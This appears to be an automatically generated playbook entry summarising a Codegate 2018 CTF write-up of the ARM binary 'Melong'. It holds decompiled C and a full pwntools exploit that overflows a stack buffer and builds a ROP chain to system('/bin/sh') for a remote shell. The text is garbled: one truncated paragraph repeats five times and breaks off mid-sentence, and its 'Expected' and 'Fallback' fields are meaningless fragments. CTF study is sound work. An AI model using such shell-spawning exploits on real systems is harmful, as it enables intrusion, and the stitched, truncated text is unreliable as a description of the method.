# Melong

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E13A6F1AE7A503B3`
> Repository: pwning/public-writeup
> Original path: codegate2018/Melong/README.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2018/Melong/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Codegate 2018
**Difficulty:** 

## Description

Melong is a very simple 32-bit ARM binary that has a few menus for the physical training. The first menu, check, takes some input that are pretty meaningless but calls get_result function, which does not initialize exc2 pointer the first time. With that, we trigger the third menu, PT, which checks if the newly allocated heap pointer (with a fully controlled size) is the same as exc2 pointer. If we pass in -1 as a size, malloc will fail and ptr will be NULL. Since we haven't initialized exc2, it's also NULL. So the comparison becomes true. Then, the size is casted as "signed int", so the for loop just exits. freeing the NULL pointer has no effect. Then, the size we put in gets returned as an unsigned int. Finally, we use the fourth menu, write_diary, to read into a stack buffer. We control the size from above (0xFFFFFFFF), so it becomes a trivial buffer overflow from here. Once we put our

## Concept

Melong is a very simple 32-bit ARM binary that has a few menus for the physical training. The first menu, check, takes some input that are pretty meaningless but calls get_result function, which does not initialize exc2 pointer the first time. With that, we trigger the third menu, PT, which checks if the newly allocated heap pointer (with a fully controlled size) is the same as exc2 pointer. If we pass in -1 as a size, malloc will fail and ptr will be NULL. Since we haven't initialized exc2, it's also NULL. So the comparison becomes true. Then, the size is casted as "signed int", so the for loop just exits. freeing the NULL pointer has no effect. Then, the size we put in gets returned as an unsigned int. Finally, we use the fourth menu, write_diary, to read into a stack buffer. We control the size from above (0xFFFFFFFF), so it becomes a trivial buffer overflow from here. Once we put our

## Objective

Reproduce the documented solution for Melong and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Melong - Pwnable Challenge
- Melong - Pwnable Challenge (command 2)
- Melong - Pwnable Challenge (command 3)

## Tools

python, pwntools

## Phases

### analysis: Melong - Pwnable Challenge

Melong is a very simple 32-bit ARM binary that has a few menus for the physical training. The first menu, check, takes some input that are pretty meaningless but calls get_result function, which does not initialize exc2 pointer the first time. With that, we trigger the third menu, PT, which checks if the newly allocated heap pointer (with a fully controlled size) is the same as exc2 pointer. If we pass in -1 as a size, malloc will fail and ptr will be NULL. Since we haven't initialized exc2, it'

Documented artifact:
1. Check your bmi
2. Exercise
3. Register personal training
4. Write daily record
5. Have some health menu
6. Out of the gym

**Expected:** returned as an unsigned int.

**Fallback:** If we pass in -1 as a size, malloc will fail and ptr will be NULL.

### analysis: Melong - Pwnable Challenge (command 2)

Melong is a very simple 32-bit ARM binary that has a few menus for the physical training. The first menu, check, takes some input that are pretty meaningless but calls get_result function, which does not initialize exc2 pointer the first time. With that, we trigger the third menu, PT, which checks if the newly allocated heap pointer (with a fully controlled size) is the same as exc2 pointer. If we pass in -1 as a size, malloc will fail and ptr will be NULL. Since we haven't initialized exc2, it'

```c
size_t PT()
{
  size_t v0; // r3
  size_t size; // [sp+4h] [bp-10h]
  void *ptr; // [sp+8h] [bp-Ch]
  int i; // [sp+Ch] [bp-8h]

  puts("Let's start personal training");
  puts("How long do you want to take personal training?");
  _isoc99_scanf("%d", &size);
  ptr = malloc(size);
  if ( ptr == (void *)exc2 )
  {
    puts("Okay, start to exercise!");
    for ( i = 0; i < (signed int)size; ++i )
    {
      puts("you are getting healthy..");
      sleep(1u);
    }
    free(ptr);
    v0 = size;
  }
  else
  {
    puts("Check your bmi again!!");
    free(ptr);
    v0 = 0;
  }
  return v0;
}
```

**Expected:** returned as an unsigned int.

**Fallback:** If we pass in -1 as a size, malloc will fail and ptr will be NULL.

### analysis: Melong - Pwnable Challenge (command 3)

Melong is a very simple 32-bit ARM binary that has a few menus for the physical training. The first menu, check, takes some input that are pretty meaningless but calls get_result function, which does not initialize exc2 pointer the first time. With that, we trigger the third menu, PT, which checks if the newly allocated heap pointer (with a fully controlled size) is the same as exc2 pointer. If we pass in -1 as a size, malloc will fail and ptr will be NULL. Since we haven't initialized exc2, it'

```python
from pwn import *
import time

context.update(arch='arm')
r = remote('ch41l3ng3s.codegate.kr', 1199)

puts = 0xf66e4770
libc = puts - 0x5e770
system = libc + 0x38634
binsh = libc + 0x12121c

pop_r0 = p32(0x11BBC)

# For leak
#rop  = pop_r0
#rop += p32(0x2301C) # puts_ptr in GOT
#rop += p32(0x104A8) # puts
#rop += p32(0x104F0) # abort

# For shell
rop  = pop_r0
rop += p32(binsh)
rop += p32(system)

r.sendline('1')
r.sendline('0')
r.sendline('0')
r.sendline('3')
r.sendline('-1')
r.sendline('4')
r.sendline('A' * 84 + rop)
pause()

r.sendline('6')

r.readuntil('See you again :)\n')
#puts = u32(r.read(4))
r.interactive()
```

**Expected:** returned as an unsigned int.

**Fallback:** If we pass in -1 as a size, malloc will fail and ptr will be NULL.

## Source

- Repository: `pwning/public-writeup`
- Path: `codegate2018/Melong/README.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2018/Melong/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
